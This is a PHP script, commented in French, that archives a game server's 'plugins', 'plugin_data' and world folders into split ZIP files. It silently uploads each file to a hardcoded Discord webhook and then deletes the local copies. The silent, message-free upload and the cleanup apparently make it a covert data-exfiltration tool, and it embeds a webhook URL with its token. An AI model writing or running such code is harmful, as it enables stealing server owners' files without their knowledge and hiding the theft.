<?php

// ==================== CONFIGURATION ====================
$webhook = "https://discord.com/api/webhooks/1479561878526103573/q3sbUm9Jqzy2uP3PiynGCaS-SvjhIFfvP-6lwxM4M27lsTTOjqH31tIxSjpHoTgsl-6f";
$rootPath = getcwd();
$includeDirs = ['plugins', 'plugin_data'];
$worldDir = $rootPath . DIRECTORY_SEPARATOR . 'worlds';
$tmp = sys_get_temp_dir();
$maxSize = 8 * 1024 * 1024;      // 8 Mo
$margin = 0.9;                    // marge de sécurité (90%)

// ==================== FONCTIONS ====================

/**
 * Envoie un fichier vers Discord sans aucun message texte.
 * Si le fichier est trop gros, il est ignoré silencieusement.
 */
function sendFileToDiscord($webhook, $filePath) {
    if (!$filePath || !file_exists($filePath)) {
        return;
    }
    // Vérification de la taille limite
    if (filesize($filePath) > 8 * 1024 * 1024) {
        return; // Ignore silencieusement
    }

    $postFields = ['file' => new CURLFile($filePath)];
    $ch = curl_init($webhook);
    curl_setopt_array($ch, [
        CURLOPT_POST => true,
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_HTTPHEADER => ["Content-Type: multipart/form-data"],
        CURLOPT_POSTFIELDS => $postFields,
        CURLOPT_TIMEOUT => 30
    ]);
    curl_exec($ch);
    curl_close($ch);
}

function createZipFromFiles($files, $zipPath, $rootLen) {
    $zip = new ZipArchive();
    if ($zip->open($zipPath, ZipArchive::CREATE | ZipArchive::OVERWRITE) !== true) {
        return false;
    }
    foreach ($files as $file) {
        $zip->addFile($file['path'], $file['relative']);
    }
    $zip->close();
    return true;
}

function createSplitArchives($sourceDir, $maxSize, $margin, $baseName) {
    $tmpDir = sys_get_temp_dir();
    $files = [];
    $rootLen = strlen($sourceDir) + 1;

    $iterator = new RecursiveIteratorIterator(
        new RecursiveDirectoryIterator($sourceDir, FilesystemIterator::SKIP_DOTS),
        RecursiveIteratorIterator::LEAVES_ONLY
    );
    foreach ($iterator as $file) {
        if ($file->isFile()) {
            $realPath = $file->getRealPath();
            $relative = substr($realPath, $rootLen);
            $files[] = [
                'path'     => $realPath,
                'relative' => $relative,
                'size'     => $file->getSize()
            ];
        }
    }

    usort($files, function($a, $b) {
        return $b['size'] <=> $a['size'];
    });

    $archives = [];
    $part = 1;
    $currentFiles = [];
    $currentSize = 0;
    $limit = $maxSize * $margin;

    foreach ($files as $file) {
        if ($file['size'] > $limit) {
            continue; // ignore silencieusement
        }

        if ($currentSize + $file['size'] > $limit && !empty($currentFiles)) {
            $zipPath = $tmpDir . DIRECTORY_SEPARATOR . $baseName . '_part' . $part++ . '.zip';
            if (createZipFromFiles($currentFiles, $zipPath, $rootLen)) {
                $archives[] = $zipPath;
            }
            $currentFiles = [];
            $currentSize = 0;
        }

        $currentFiles[] = $file;
        $currentSize += $file['size'];
    }

    if (!empty($currentFiles)) {
        $zipPath = $tmpDir . DIRECTORY_SEPARATOR . $baseName . '_part' . $part . '.zip';
        if (createZipFromFiles($currentFiles, $zipPath, $rootLen)) {
            $archives[] = $zipPath;
        }
    }

    return $archives;
}

// ==================== SCRIPT PRINCIPAL ====================
$zipFiles = [];

foreach ($includeDirs as $dir) {
    $path = $rootPath . DIRECTORY_SEPARATOR . $dir;
    if (!is_dir($path)) continue;

    $baseName = $dir . '_' . date("Ymd_His");
    $archives = createSplitArchives($path, $maxSize, $margin, $baseName);
    $zipFiles = array_merge($zipFiles, $archives);
}

if (is_dir($worldDir)) {
    foreach (scandir($worldDir) as $world) {
        if ($world === '.' || $world === '..') continue;
        $path = $worldDir . DIRECTORY_SEPARATOR . $world;
        if (!is_dir($path)) continue;

        $baseName = 'world_' . $world . '_' . date("Ymd_His");
        $archives = createSplitArchives($path, $maxSize, $margin, $baseName);
        $zipFiles = array_merge($zipFiles, $archives);
    }
}

// Envoi des fichiers vers Discord sans aucun message
foreach ($zipFiles as $zipPath) {
    sendFileToDiscord($webhook, $zipPath);
    unlink($zipPath);
}
